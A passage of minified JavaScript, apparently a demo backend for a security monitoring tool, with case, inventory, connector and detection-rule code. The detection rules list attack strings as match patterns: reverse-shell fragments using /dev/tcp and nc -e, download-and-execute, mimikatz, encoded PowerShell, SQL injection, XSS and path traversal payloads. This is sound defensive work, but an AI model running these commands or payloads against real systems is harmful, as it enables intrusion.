Bi(n))e.kind===t&&t!==`user`&&r(e.name);return[...n.values()].filter(e=>t!==`user`||!vt(e)).map(n=>Ki(e,t,n)).sort((e,t)=>t.points-e.points||e.name.localeCompare(t.name))}var Yi={equipo:`host`,usuario:`user`,direccion:`address`,baja:`low`,alta:`high`,critica:`critical`},Xi=e=>e.trim().toLowerCase().normalize(`NFD`).replace(/\p{Mn}/gu,``),Zi=e=>Yi[Xi(e)]??Xi(e);function Qi(e){let t=e.split(`
`,1)[0]?.includes(`;`)?`;`:`,`,[n=[],...r]=e.split(/\r?\n/).map(e=>e.split(t)),i=[],a=[];return/^(?:kind|tipo)$/.test(Xi(n[0]??``))?(r.forEach((e,t)=>{if(e.every(e=>e.trim()===``))return;let[n=``,r=``,o=``,s=``,c=``]=e,l=t+2,u=Zi(n),d=o.trim()===``?`normal`:Zi(o);u!==`host`&&u!==`user`&&u!==`address`?i.push({line:l,code:`kind`,value:n}):d in Ze?a.push({kind:u,name:r.trim(),importance:d,owner:s.trim()||null,note:c.trim()||null}):i.push({line:l,code:`importance`,value:o})}),{found:a,problems:i}):(i.push({line:1,code:`no-titles`,value:n.join(`, `).slice(0,80)}),{found:a,problems:i})}function $i(e){return[y.get(`/api/entities`,({request:t})=>{let n=Le.safeParse(O(t));if(!n.success)return D(n.error);let{kind:r,q:i,show:a,offset:o,limit:s}=n.data,c=e(),l={host:Ji(c,`host`),user:Ji(c,`user`),address:Ji(c,`address`)},u=l[r].filter(({points:e,name:t,owner:n,note:r})=>(a===`all`||e>0)&&(!i||`${t} ${n??``} ${r??``}`.toLowerCase().includes(i.toLowerCase()))),d=e=>l[e].filter(({points:e})=>e>0).length,f={items:u.slice(o,o+s),total:u.length,atRisk:{host:d(`host`),user:d(`user`),address:d(`address`)},full:null,countries:r===`address`?Li:null};return b.json(f)}),y.get(`/api/entities/:kind/:name`,({params:t})=>{let n=$e.safeParse(t);if(!n.success)return D(n.error);let{kind:r,name:i}=n.data,a=Date.now(),o=Hi(e(),r,i,a),s=Ki(e(),r,i,a),c={entity:s,reasons:Ui(o,a),alerts:o.slice(0,100),countries:s.address?.country?Li:null,threats:r===`address`?Ni([i]):[]};return b.json(c)}),y.patch(`/api/entities/:kind/:name`,async({params:t,request:n})=>{let r=$e.safeParse(t);if(!r.success)return D(r.error);let i=Ve.safeParse(await k(n));if(!i.success)return D(i.error);let{kind:a,name:o}=r.data;if(a===`user`&&vt(o))return E(400,`Invalid path`);let s=H(a,o),c=V.get(s)??{name:o,importance:`normal`,owner:null,note:null},{importance:l=c.importance,owner:u=c.owner,note:d=c.note}=i.data;return l===`normal`&&u===null&&d===null?V.delete(s):V.set(s,{name:c.name,importance:l,owner:u,note:d}),R({actor:P(),action:`entity.update`,target:o,details:{kind:a,importance:l,owner:u,note:d}}),b.json(Ki(e(),a,o))}),y.get(`/api/inventory`,()=>{let e=[...V].map(([e,{name:t,importance:n,owner:r,note:i}])=>[e.split(` `,1)[0],t,n,r??``,i??``].join(`,`));return new b([`kind,name,importance,owner,note`,...e,``].join(`\r
`),{headers:{"Content-Type":`text/csv; charset=utf-8`}})}),y.post(`/api/inventory`,async({request:e})=>{let t=ke.safeParse(await k(e));if(!t.success)return D(t.error);let{found:n,problems:r}=Qi(t.data.text),i=n.map(({kind:e,name:t})=>V.get(H(e,t))),a=n.filter((e,t)=>{let n=i[t];return n?.importance===e.importance&&n.owner===e.owner&&n.note===e.note}).length,o=i.filter(e=>e===void 0).length,s=t.data.apply&&r.length===0;if(s){for(let{kind:e,...t}of n)V.set(H(e,t.name),t);R({actor:P(),action:`entity.import`,target:null,details:{added:o,changed:n.length-o-a,rows:n.length}})}let c={added:o,changed:n.length-o-a,same:a,wrong:r.length,problems:r,applied:s};return b.json(c)})]}var ea=e=>new Date(Date.now()-e*24*60*60*1e3).toISOString(),ta=`01930f6e-8a4b-7c2d-9e1f-ac7100000001`,na=()=>[{id:ta,name:`Block an address`,description:`The firewall drops what comes from it for a day, and then lets it in again.`,target:`address`,approvers:`other`,enabled:!0,host:`firewall.example.org`,lastRun:{at:ea(3),state:`done`},createdAt:ea(40),updatedAt:ea(40)},{id:`01930f6e-8a4b-7c2d-9e1f-ac7100000002`,name:`Disable a user`,description:`Closes the account in the directory and ends its sessions. Undo it there.`,target:`user`,approvers:`other`,enabled:!0,host:`directory.example.org`,lastRun:null,createdAt:ea(40),updatedAt:ea(12)}],ra=6e4,ia=60*ra,aa=e=>`01930f6e-8a4b-7c2d-9e1f-ca5e${e.toString(16).padStart(8,`0`)}`,oa,sa=0;function ca(){return sa+=1,aa(sa)}function U(e,t,n=P(),r=new Date){e.entries.push({id:ca(),at:r.toISOString(),by:n,action:t}),e.updatedAt=r.toISOString()}function la(e,t,n,r=new Date){let i={id:ca(),number:Math.max(0,...e.map(({number:e})=>e))+1,title:t,ownerId:null,openedAt:r.toISOString(),openedBy:n,end:null,updatedAt:r.toISOString(),alertIds:new Set,entries:[],tasks:[],runs:[]};return e.push(i),i}var ua=e=>({count:e.length,first:e.slice(0,20).map(({id:e,ruleTitle:t})=>({id:e,title:t}))}),da=`203.0.113.77`,fa=`10.20.9.5`;function pa({alerts:e}){let t=[],n=Rr.analyst,r=e=>$r().find(t=>t.username===e)?.id??null,i=t=>e.filter(({status:e,entities:n})=>e!==`new`&&n.ips.includes(t)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen)),a=(e,t)=>new Date(Date.parse(e?.firstSeen??new Date().toISOString())+t*ra),o=i(fa),s=a(o[0],35),c=la(t,`Something is trying every page of web-02`,A,s);c.ownerId=r(A),c.alertIds=new Set(o.map(({id:e})=>e)),U(c,{kind:`opened`,alerts:o.length},A,s);let l={by:A,resolution:`false_positive`,summary:`It is our own scanner, which runs once a month. Next time there will be an exception for its address.`};c.end={...l,at:a(o[0],110).toISOString()};let{by:u,...d}=l;U(c,{kind:`closed`,...d,alerts:0},u,a(o[0],110));let[f,p]=i(da),m=la(t,`Somebody got into bastion-01 as deploy`,A,a(f,20));return m.ownerId=r(n),m.alertIds=new Set([f,p].flatMap(e=>e?.id??[])),U(m,{kind:`opened`,alerts:1},A,a(f,20)),U(m,{kind:`owner`,from:A,to:n},A,a(f,21)),U(m,{kind:`comment`,text:`I called whoever uses deploy: it was not them.
The account is closed, its keys are changed, and the disk of the machine is being copied.`},n,a(f,75)),p&&U(m,{kind:`added`,alerts:ua([p])},n,a(p,4)),U(m,{kind:`comment`,text:`The same address is on web-01 now. I am looking at what it left there.`},n,a(p,9)),ma(m,n,a(f,22),a(p,12)),t}function ma(e,t,n,r){let i=(e,r)=>({id:ca(),text:e,state:r===null?`open`:`done`,guide:null,index:null,addedAt:n.toISOString(),addedBy:t,endedAt:r?.at.toISOString()??null,endedBy:r===null?null:t,note:r?.note??null});e.tasks=[i(`Change the keys of deploy on every server that has them`,{at:r,note:`It had one on six servers. All of them are new.`}),i(`Look for the same address in the other servers, a week back`,null)];let[a]=na().filter(({id:e})=>e===ta);if(a===void 0)return;let{id:o,name:s,description:c,host:l,approvers:u}=a,d={id:ca(),action:{id:o,name:s,description:c,host:l,approvers:u},target:{kind:`address`,name:da},reason:`It guessed the password of deploy, and hours later it came back through the web.`,state:`waiting`,askedAt:new Date(Date.now()-6*ra).toISOString(),askedBy:t,expiresAt:new Date(Date.now()-6*ra+24*ia).toISOString(),decidedAt:null,decidedBy:null,note:null,endedAt:null,error:null};e.runs=[d];let{target:f,reason:p}=d;U(e,{kind:`asked`,run:d.id,action:s,target:f,reason:p},t,new Date(d.askedAt))}var W=e=>oa??=pa(e),ha=({id:e,number:t,title:n,end:r})=>({id:e,number:t,title:n,state:r===null?`open`:`closed`});function ga(e,t){let n=W(e).find(({alertIds:e})=>e.has(t));return n===void 0?null:ha(n)}var _a=(e,{alertIds:t})=>e.alerts.filter(({id:e})=>t.has(e)).toSorted((e,t)=>Date.parse(e.firstSeen)-Date.parse(t.firstSeen));function va(e,t){let n=_a(e,t),r=n.map(({createdAt:e})=>e).toSorted();return{...ha(t),level:n.toSorted((e,t)=>At(t.level)-At(e.level))[0]?.level??null,owner:$r(!0).find(({id:e})=>e===t.ownerId)??null,alerts:n.length,openAlerts:n.filter(({status:e})=>e!==`closed`).length,firstAlertAt:r[0]??null,openedAt:t.openedAt,openedBy:t.openedBy,closedAt:t.end?.at??null,closedBy:t.end?.by??null,resolution:t.end?.resolution??null,summary:t.end?.summary??null,waitingActions:t.runs.filter(({state:e})=>e===`waiting`).length,updatedAt:t.updatedAt}}function ya(e,t){let n=({host:e,entities:{hosts:t,users:n,ips:r}})=>[...[e??[],t].flat().map(e=>`host ${e.toLowerCase()}`),...n.filter(e=>!vt(e)).map(e=>`user ${e.toLowerCase()}`),...r.map(e=>`address ${e}`)],r=new Set(n(t)),i=24*ia;return Date.parse(e.firstSeen)<=Date.parse(t.lastSeen)+i&&Date.parse(t.firstSeen)<=Date.parse(e.lastSeen)+i&&n(e).some(e=>r.has(e))}function ba(e,t){let n=new Set(t.map(({id:e})=>e));return e.alerts.filter(({id:t,status:r})=>r!==`closed`&&!n.has(t)&&!ga(e,t)).filter(e=>t.some(t=>ya(e,t))).toSorted((e,t)=>At(t.level)-At(e.level)||Date.parse(t.lastSeen)-Date.parse(e.lastSeen)).slice(0,50)}var xa=1500;function Sa(e){for(let t of e.runs){if(t.state!==`sending`||t.decidedAt===null)continue;let n=new Date(Date.parse(t.decidedAt)+xa);if(n.getTime()>Date.now())continue;t.state=`done`,t.endedAt=n.toISOString();let{id:r,action:i,target:a}=t;U(e,{kind:`ran`,run:r,action:i.name,target:a,state:`done`,error:null},`Ámbar`,n)}}function Ca(e,t,n){let r=new Date().toISOString(),{id:i,action:a,target:o}=t;Object.assign(t,{state:`rejected`,decidedAt:r,decidedBy:P(),endedAt:r,note:n}),U(e,{kind:`rejected`,run:i,action:a.name,target:o,note:n})}function wa(e,t){let n=_a(e,t);return Sa(t),{case:va(e,t),alerts:n,entries:t.entries,near:t.end===null?ba(e,n):[],tasks:t.tasks.map(({index:e,...t})=>t),runs:t.runs.map(t=>{let{kind:r,name:i}=t.target,{importance:a,owner:o,address:s}=Ki(e,r,i);return{...t,named:n.some(({host:e,entities:t})=>(r===`address`?t.ips:r===`user`?t.users:[e??[],t.hosts].flat()).includes(i)),about:{importance:a,owner:o,address:s}}})}}var Ta=(e,t)=>W(e).find(e=>e.id===t),Ea=e=>W(e).map(t=>va(e,t));function Da(e,t){let n=W(e).find(e=>e.id===t);return n&&wa(e,n)}var G=(e,t=e)=>E(409,`Conflict`,`The case cannot be changed so`,[{path:e,message:t}]),Oa=()=>E(404,`Not Found`,`Case not found`),ka=()=>E(401,`Unauthorized`,`Sign in to continue`);function Aa(e,t,n){let r=W(e).filter(e=>e!==t&&n.some(t=>e.alertIds.has(t)));if(r.length>0)return G(`in-other-case`,r.map(({number:e})=>e).join(`, `));let i=e.alerts.filter(({id:e})=>n.includes(e)&&!t.alertIds.has(e));if(t.alertIds.size+i.length>500)return G(`too-many-alerts`);for(let e of i)t.alertIds.add(e.id),e.status===`new`&&(e.status=`acknowledged`);return i}var ja=e=>{let t=e.toSorted((e,t)=>e-t),n=Math.floor(t.length/2);return t.length===0?null:t.length%2==1?t[n]??null:((t[n-1]??0)+(t[n]??0))/2};function Ma(e){return async function(t,n,{schema:r,action:i,needs:a},o){if(!N())return ka();let s=v.safeParse(t);if(!s.success)return D(s.error);let c=r.safeParse(await k(n));if(!c.success)return D(c.error);let l=e(),u=W(l).find(({id:e})=>e===s.data.id);if(u===void 0)return Oa();if(a!==void 0&&ha(u).state!==a)return G(a===`open`?`closed`:`not-closed`);let d=u.entries.length,f=await o(u,c.data,l);if(f)return f;if(u.entries.length>d){let{number:e}=u;R({actor:P(),action:i,target:u.id,details:{number:e}})}return b.json(wa(l,u))}}function Na(e){let n=Ma(e);return[y.get(`/api/cases`,({request:t})=>{if(!N())return ka();let n=Ge.safeParse(O(t));if(!n.success)return D(n.error);let{state:r,owner:i,q:a,cursor:o,limit:s}=n.data,c=e(),l=i===`me`?Qr()?.id:i===`nobody`?null:i,u=W(c).filter(e=>!r||r.includes(ha(e).state)).filter(e=>l===void 0||e.ownerId===l).filter(({title:e,number:t})=>(a?.toLowerCase().split(/\s+/)??[]).every(n=>e.toLowerCase().includes(n)||n.replace(`#`,``)===`${t}`)).filter(({number:e})=>o===void 0||e<Number(atob(o))).toSorted((e,t)=>t.number-e.number),d=u.slice(0,s),f=d.at(-1);return b.json({items:d.map(e=>va(c,e)),nextCursor:u.length>s&&f?btoa(`${f.number}`).replace(/=+$/,``):null})}),y.post(`/api/cases`,async({request:t})=>{if(!N())return ka();let n=o.safeParse(await k(t));if(!n.success)return D(n.error);let r=e(),i=W(r),{title:a,alertIds:s,ownerId:c=Qr()?.id??null}=n.data;if(c!==null&&!$r().some(({id:e})=>e===c))return G(`owner`);let l=la(i,a,P()),u=Aa(r,l,s);return u instanceof Response?(i.pop(),u):(l.ownerId=c,U(l,{kind:`opened`,alerts:u.length}),R({actor:P(),action:`case.open`,target:l.id,details:{number:l.number,title:a,alerts:u.length}}),b.json(wa(r,l),{status:201}))}),y.get(`/api/cases/people`,()=>N()?b.json({items:$r()}):ka()),y.get(`/api/cases/times`,()=>{if(!N())return ka();let t=e(),n=W(t).map(e=>va(t,e)),r=({openedAt:e,firstAlertAt:t})=>Math.min(Date.parse(e),Date.parse(t??e)),i=(e,t)=>(Date.parse(t)-r(e))/1e3,a=n.filter(({state:e})=>e===`open`),o={days:30,opened:n.length,closed:n.length-a.length,open:a.length,withoutOwner:a.filter(({owner:e})=>e===null).length,toOpen:ja(n.map(e=>i(e,e.openedAt)).filter(e=>e>0)),toClose:ja(n.flatMap(e=>e.closedAt===null?[]:[i(e,e.closedAt)]))};return b.json(o)}),y.get(`/api/cases/near`,({request:t})=>{if(!N())return ka();let n=_e.safeParse(O(t));if(!n.success)return D(n.error);let r=e(),i=r.alerts.find(({id:e})=>e===n.data.alert);return i?b.json({alerts:ba(r,[i]),cases:W(r).filter(({end:e})=>e===null).filter(e=>_a(r,e).some(e=>ya(i,e))).toReversed().slice(0,5).map(ha)}):E(404,`Not Found`,`Alert not found`)}),y.get(`/api/cases/:id`,({params:t})=>{if(!N())return ka();let n=v.safeParse(t);if(!n.success)return D(n.error);let r=e(),i=W(r).find(({id:e})=>e===n.data.id);return i===void 0?Oa():b.json(wa(r,i))}),y.patch(`/api/cases/:id`,({params:e,request:r})=>n(e,r,{schema:t,action:`case.update`,needs:`open`},(e,{title:t,ownerId:n})=>{let r=e=>$r(!0).find(t=>t.id===e)?.username??null;if(n&&!$r().some(({id:e})=>e===n))return G(`owner`);t!==void 0&&t!==e.title&&(U(e,{kind:`title`,from:e.title,to:t}),e.title=t),n!==void 0&&n!==e.ownerId&&(U(e,{kind:`owner`,from:r(e.ownerId),to:r(n)}),e.ownerId=n)})),y.post(`/api/cases/:id/alerts`,({params:e,request:t})=>n(e,t,{schema:Ae,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=Aa(n,e,t);if(r instanceof Response)return r;r.length>0&&U(e,{kind:`added`,alerts:ua(r)})})),y.post(`/api/cases/:id/alerts/remove`,({params:e,request:t})=>n(e,t,{schema:Ae,action:`case.update`,needs:`open`},(e,{alertIds:t},n)=>{let r=_a(n,e).filter(({id:e})=>t.includes(e));for(let{id:t}of r)e.alertIds.delete(t);r.length>0&&U(e,{kind:`removed`,alerts:ua(r)})})),y.post(`/api/cases/:id/comments`,({params:e,request:t})=>n(e,t,{schema:ge,action:`case.comment`},(e,{text:t})=>{U(e,{kind:`comment`,text:t})})),y.post(`/api/cases/:id/close`,({params:e,request:t})=>n(e,t,{schema:gt,action:`case.close`,needs:`open`},(e,{resolution:t,summary:n},r)=>{let i=_a(r,e).filter(({status:e})=>e!==`closed`);for(let e of i)Object.assign(e,{status:`closed`,resolution:t,note:e.note??n});let a=new Date;for(let t of e.runs.filter(({state:e})=>e===`waiting`))Ca(e,t,null);e.end={at:a.toISOString(),by:P(),resolution:t,summary:n},U(e,{kind:`closed`,resolution:t,summary:n,alerts:i.length},void 0,a)})),y.post(`/api/cases/:id/reopen`,({params:e,request:t})=>n(e,t,{schema:St(),action:`case.reopen`,needs:`closed`},e=>{e.end=null,U(e,{kind:`reopened`})}))]}var Pa=6e4,Fa=`00000000-0000-4000-8000-00000000aaaa`;function Ia(e=Date.now()){let t=t=>new Date(e-t*Pa).toISOString(),n={tenantId:Fa,clientId:`00000000-0000-4000-8000-00000000bbbb`,contentTypes:[`Audit.AzureActiveDirectory`,`Audit.Exchange`],domains:[`example.org`,`example.onmicrosoft.com`],pollSeconds:300};return[{id:`01930f6e-8a4b-7c2d-9e1f-00000000c001`,kind:`m365`,name:`m365-andes`,enabled:!0,settings:n,status:`ok`,lastRunAt:t(2),lastSuccessAt:t(2),nextRunAt:t(-3),failures:0,lastError:null,progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(2)},{contentType:`Audit.Exchange`,readThrough:t(2)}],contentLost:0,eventsStored:18420,createdAt:t(12960),updatedAt:t(12960)},{id:`01930f6e-8a4b-7c2d-9e1f-00000000c002`,kind:`m365`,name:`m365-sucursal`,enabled:!0,settings:{...n,contentTypes:[`Audit.AzureActiveDirectory`],pollSeconds:900},status:`failing`,lastRunAt:t(4),lastSuccessAt:t(4320),nextRunAt:t(-28),failures:6,lastError:{code:`auth_failed`,message:jr(`token request refused (HTTP 401) invalid_client (AADSTS7000215)`,T.script),at:t(4)},progress:[{contentType:`Audit.AzureActiveDirectory`,readThrough:t(4320)}],contentLost:1,eventsStored:2310,createdAt:t(28800),updatedAt:t(28800)}]}var K=Ia(),La=[],Ra=!0;function za(){return K}function q(e,t,n){return b.json({type:`about:blank`,title:t,status:e,detail:n},{status:e,headers:{"Content-Type":`application/problem+json`}})}var Ba=()=>q(401,`Unauthorized`,`Sign in to continue`),Va=()=>q(503,`Service Unavailable`,`Connectors are off on this server: set CONNECTOR_SECRET_KEY and restart`),Ha=()=>q(409,`Conflict`,`This version of Centinela cannot read this connector as it is stored; remove it and add it again`);async function Ua(e){try{return await e.json()}catch{return}}var Wa=100;function Ga(){return[y.get(`/api/connectors`,()=>N()?b.json({items:[...K].sort((e,t)=>e.name.localeCompare(t.name)).map(e=>Ra?e:{...e,status:`unavailable`}),unreadable:La,available:Ra}):Ba()),y.post(`/api/connectors`,async({request:e})=>{if(!N())return Ba();let t=pt.safeParse(await Ua(e));if(!t.success)return q(400,`Bad Request`,`Invalid body`);if(!Ra)return Va();if(K.length>=20)return q(409,`Conflict`,`At most 20 connectors; remove one first`);if(K.some(e=>e.name===t.data.name))return q(409,`Conflict`,`A connector with this name exists`);Wa+=1;let n=new Date().toISOString(),r={id:`01930f6e-8a4b-7c2d-9e1f-${Wa.toString(16).padStart(12,`0`)}`,kind:t.data.kind,name:t.data.name,enabled:!0,settings:t.data.settings,status:`waiting`,lastRunAt:null,lastSuccessAt:null,nextRunAt:null,failures:0,lastError:null,progress:t.data.settings.contentTypes.map(e=>({contentType:e,readThrough:null})),contentLost:0,eventsStored:0,createdAt:n,updatedAt:n};return K.push(r),R({actor:P(),action:`connector.create`,target:r.id,details:{kind:r.kind,name:r.name}}),b.json(r,{status:201})}),y.patch(`/api/connectors/:id`,async({params:e,request:t})=>{if(!N())return Ba();let n=v.safeParse(e),r=rt.safeParse(await Ua(t));if(!n.success||!r.success)return q(400,`Bad Request`,`Invalid body`);if(r.data.credentials!==void 0&&!Ra)return Va();if(La.some(e=>e.id===n.data.id))return Ha();let i=K.find(e=>e.id===n.data.id);return i?(r.data.enabled!==void 0&&(i.enabled=r.data.enabled),r.data.settings!==void 0&&(i.settings=r.data.settings),i.failures=0,i.nextRunAt=null,i.status=i.enabled?i.lastRunAt===null?`waiting`:i.status:`disabled`,i.updatedAt=new Date().toISOString(),R({actor:P(),action:`connector.update`,target:i.id,details:{name:i.name,...r.data.enabled===void 0?{}:{enabled:r.data.enabled},...r.data.credentials===void 0?{}:{credentials:`replaced`}}}),b.json(i)):q(404,`Not Found`,`Connector not found`)}),y.delete(`/api/connectors/:id`,({params:e})=>{if(!N())return Ba();let t=v.safeParse(e),n=t.success?K.find(e=>e.id===t.data.id)??La.find(e=>e.id===t.data.id):void 0;return n?(K=K.filter(e=>e!==n),La=La.filter(e=>e!==n),R({actor:P(),action:`connector.delete`,target:n.id,details:{kind:n.kind,name:n.name}}),new b(null,{status:204})):q(404,`Not Found`,`Connector not found`)}),y.post(`/api/connectors/:id/test`,({params:e})=>{if(!N())return Ba();if(!Ra)return Va();let t=v.safeParse(e);if(t.success&&La.some(e=>e.id===t.data.id))return Ha();let n=t.success?K.find(e=>e.id===t.data.id):void 0;if(!n)return q(404,`Not Found`,`Connector not found`);let r=new Date().toISOString(),i=n.lastError?.code===`auth_failed`?{ok:!1,error:{...n.lastError,at:r},subscriptions:[],checkedAt:r}:{ok:!0,error:null,subscriptions:n.settings.contentTypes,checkedAt:r};return b.json(i)})]}var Ka=e=>e.replaceAll(/[\\^$.*+?()[\]{}|/]/g,`\\$&`),qa=e=>e.map(e=>typeof e==`string`?Ka(e):e.any===`many`?`.*`:`.`).join(``);function Ja(e,t){let n={source:e.source,host:e.host,category:e.category,action:e.action,outcome:e.outcome,user:e.user,ip:e.srcIp,port:e.srcPort,message:e.message},r=(Object.hasOwn(n,t)?n[t]:void 0)??e.fields[t];return r==null?void 0:String(r)}function Ya(e){let t=e.split(`.`).map(Number);return t.length===4&&t.every(e=>e>=0&&e<=255)?t.reduce((e,t)=>e*256+t,0):void 0}function Xa(e,t){switch(t.kind){case`present`:return!0;case`like`:return RegExp(`^${qa(t.pattern)}$`,`isu`).test(e);case`compare`:{let n=Number(e);if(Number.isNaN(n))return!1;let{op:r,number:i}=t;return r===`<`?n<i:r===`<=`?n<=i:r===`>`?n>i:n>=i}case`network`:{let[n,r]=[Ya(e),Ya(t.address)];if(n===void 0||r===void 0)return e===t.address;let i=2**(32-t.bits);return Math.floor(n/i)===Math.floor(r/i)}}}function Za(e,t){switch(e.kind){case`everything`:return!0;case`and`:return e.parts.every(e=>Za(e,t));case`or`:return e.parts.some(e=>Za(e,t));case`not`:return!Za(e.part,t);case`field`:{let n=Ja(t,e.field);return n!==void 0&&Xa(n,e.test)}case`text`:{let n=RegExp(`(?:^|[^\\p{L}\\p{N}])${qa(e.pattern)}`,`isu`);return[t.message,t.host,t.user,t.srcIp,...Object.values(t.fields)].some(e=>e!=null&&n.test(String(e)))}}}var Qa=[{id:`centinela-host-silent`,level:`medium`,title:{en:`A host stopped sending events`,es:`Un host dejó de enviar eventos`},description:{en:`Ámbar has received nothing from this host for longer than its limit. The machine may be off or disconnected, or someone may have stopped or reconfigured its log shipper to hide what they do. Check that the host is up and its shipper running; if the silence is expected (a laptop that comes and goes), set the host to have no limit.`,es:`Ámbar no ha recibido nada de este host durante más tiempo que su límite. La máquina puede estar apagada o desconectada, o alguien pudo detener o cambiar su agente de envío de logs para ocultar lo que hace. Revisa que el host esté encendido y su agente funcionando; si el silencio es normal (una laptop que va y viene), quítale el límite al host.`},techniques:[`T1685`],tactics:[`defense-impairment`]},{id:`centinela-archive-stuck`,level:`medium`,title:{en:`The archive of events is not working`,es:`El archivo de eventos no funciona`},description:{en:`For more than an hour Ámbar has not been able to write the days of events that should leave its database, so they stay in it and it grows. If its disk fills, no more events are stored. The disk of the archive may be full or not mounted, or the server may have lost its permissions on the folder. The Events page says which of them it is, and the log of the server says more.`,es:`Desde hace más de una hora Ámbar no puede escribir los días de eventos que deberían salir de su base de datos, así que se quedan ahí y la base crece. Si su disco se llena, ya no se guarda ningún evento. El disco del archivo puede estar lleno o sin montar, o el servidor pudo perder los permisos sobre la carpeta. La página de Eventos dice cuál es el caso, y el registro del servidor dice más.`},techniques:[],tactics:[]}];function $a(e){return Qa.find(t=>t.id===e)??null}var eo=6e4,to=60,J=(...e)=>({field:null,kind:`contains`,oneOf:e}),no=(...e)=>({field:`CommandLine`,kind:`contains`,oneOf:e}),ro=(...e)=>({field:`CommandLine`,kind:`contains`,allOf:e}),io=(...e)=>({field:`Image`,kind:`ends`,oneOf:e}),ao=e=>({field:`event.action`,kind:`is`,oneOf:[e]}),oo={field:`cs-method`,kind:`is`,oneOf:[`GET`]},so={"centinela-user-created":{reasons:[ao(`user_created`)]},"centinela-user-added-to-privileged-group":{reasons:[ao(`user_added_to_group`)]},"centinela-sudo-user-not-in-sudoers":{reasons:[ao(`sudo_not_in_sudoers`)]},"centinela-sudo-auth-failure":{reasons:[ao(`sudo_auth_failure`)]},lnx_shell_susp_commands:{reasons:[{field:null,kind:`pattern`,oneOf:[`*wget *; chmod +x*`]}]},lnx_shell_susp_rev_shells:{reasons:[J(`bash -i >& /dev/tcp/`,`nc -e /bin/sh `)]},lnx_privileged_user_creation:{reasons:[J(`new user`),J(`GID=0,`,`UID=0,`,`GID=10,`,`GID=27,`)]},lnx_file_copy:{reasons:[J(`scp `,`rsync `,`sftp `),J(`@`,`:`)]},web_susp_useragents:{reasons:[{field:`cs-user-agent`,kind:`contains`,oneOf:[`Nikto/`,`sqlmap/`,`gobuster/`,`WPScan v`,`Nmap Scripting Engine`,`zgrab/`]}]},web_sql_injection_in_access_logs:{reasons:[oo,{field:null,kind:`pattern`,oneOf:[`select%20*%20`]},J(`select%20version()`,`UNION%20ALL%20SELECT`,`UNION%20SELECT`)],exceptions:!0},web_path_traversal_exploitation_attempt:{reasons:[{field:`cs-uri-query`,kind:`contains`,oneOf:[`../../../etc/`,`..%252f..%252f..%252fetc%252f`]}]},web_jndi_exploit:{reasons:[J(`/Basic/Command/Base64/`,`/Basic/ReverseShell/`)]},web_xss_in_access_logs:{reasons:[oo,J(`=<script>`,`=%3Cscript%3E`,`document.cookie`,` onerror=`)],exceptions:!0},web_win_webshells_in_access_logs:{reasons:[oo,J(`=whoami`,`=net+user`,`=cmd%20/c%`)]},web_ssti_in_access_logs:{reasons:[oo,J(`={{`,`=%7B%7B`,"=${")],exceptions:!0},proc_creation_win_office_spawn_exe_from_users_directory:{reasons:[{field:`ParentImage`,kind:`ends`,oneOf:[`\\WINWORD.EXE`,`\\EXCEL.EXE`]},{field:`Image`,kind:`starts`,oneOf:[`C:\\users\\`]},io(`.exe`)],exceptions:!0},proc_creation_win_powershell_base64_encoded_cmd:{reasons:[io(`\\powershell.exe`),no(` -e`),no(` JAB`,` SUVYI`,` SQBFAFgA`)],exceptions:!0},proc_creation_win_certutil_download:{reasons:[io(`\\certutil.exe`),no(`urlcache `,`verifyctl `),no(`http`)]},proc_creation_win_mshta_susp_execution:{reasons:[io(`\\mshta.exe`),no(`.jpg`,`.png`,`vbscript`,`.zip`)]},proc_creation_win_rundll32_susp_activity:{reasons:[ro(`url.dll`,`FileProtocolHandler`)],exceptions:!0},proc_creation_win_hktl_mimikatz_command_line:{reasons:[no(`mimikatz`),no(`sekurlsa::`,`privilege::`)]},proc_creation_win_net_user_add:{reasons:[io(`\\net.exe`,`\\net1.exe`),ro(`user`,`add`)]},proc_creation_win_conhost_legacy_option:{reasons:[{field:`IntegrityLevel`,kind:`is`,oneOf:[`High`,`S-1-16-12288`]},ro(`conhost.exe`,`0xffffffff`,`-ForceV1`)]}},co={"centinela-ssh-bruteforce":{counts:`event_count`,limits:[{is:`gte`,number:10}],valueField:null,withinMs:5*eo,same:[`source.ip`,`host.name`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-password-spraying":{counts:`value_count`,limits:[{is:`gte`,number:10}],valueField:`user.name`,withinMs:10*eo,same:[`source.ip`],rules:[`centinela-ssh-auth-failure`]},"centinela-ssh-bruteforce-success":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:30*eo,same:[`source.ip`],rules:[`centinela-ssh-bruteforce`,`centinela-ssh-auth-success`]},"centinela-privileged-account-created":{counts:`temporal_ordered`,limits:[],valueField:null,withinMs:10*eo,same:[`user.name`,`host.name`],rules:[`centinela-user-created`,`centinela-user-added-to-privileged-group`]},"centinela-web-scanning-burst":{counts:`event_count`,limits:[{is:`gte`,number:50}],valueField:null,withinMs:2*eo,same:[`source.ip`,`host.name`],rules:[`centinela-web-not-found`]}},Y=e=>e.toLowerCase(),lo=(e,t)=>e===`pattern`?t.split(`*`).filter(e=>e!==``):[t];function uo(e,t){let n=t.map(t=>({start:Y(e).indexOf(Y(t)),length:t.length})).sort((e,t)=>e.start-t.start),r=[],i=0,a=t=>{let n=i===0?0:to;t-i>144?(n>0&&r.push({text:e.slice(i,i+n),hit:!1}),r.push({cut:t-i-n-to}),r.push({text:e.slice(t-to,t),hit:!1})):t>i&&r.push({text:e.slice(i,t),hit:!1})};for(let{start:t,length:o}of n)t<i||(a(t),r.push({text:e.slice(t,t+o),hit:!0}),i=t+o);let o=e.length-i;return o>84?r.push({text:e.slice(i,i+to),hit:!1},{cut:o-to}):o>0&&r.push({text:e.slice(i),hit:!1}),r}function fo({field:e,kind:t,oneOf:n,allOf:r},i){let a=e===null?i.message:i.fields[e];if(a==null)return null;let o=String(a),s=e=>t===`ends`?Y(o).endsWith(Y(e)):t===`starts`?Y(o).startsWith(Y(e)):t===`is`?Y(o)===Y(e):lo(t,e).every(e=>Y(o).includes(Y(e))),c=r??n?.filter(s)??[];return c.length===0||!c.every(s)?null:{field:e,from:[],kind:t,wanted:[...c],encoding:null,said:uo(o,c.flatMap(e=>lo(t,e)))}}function po(e,t,n){let r=n.at(-1);if(!r)return null;let i=co[e.name??``];if(i)return{...i,type:`correlation`,percentile:null,silence:!1,same:i.same.map(e=>{let t=r.fields[e];return{field:e,value:t==null?null:String(t)}}),rules:i.rules.flatMap(e=>{let n=t.find(t=>t.name===e);return n?[{id:n.id,title:n.title}]:[]})};let 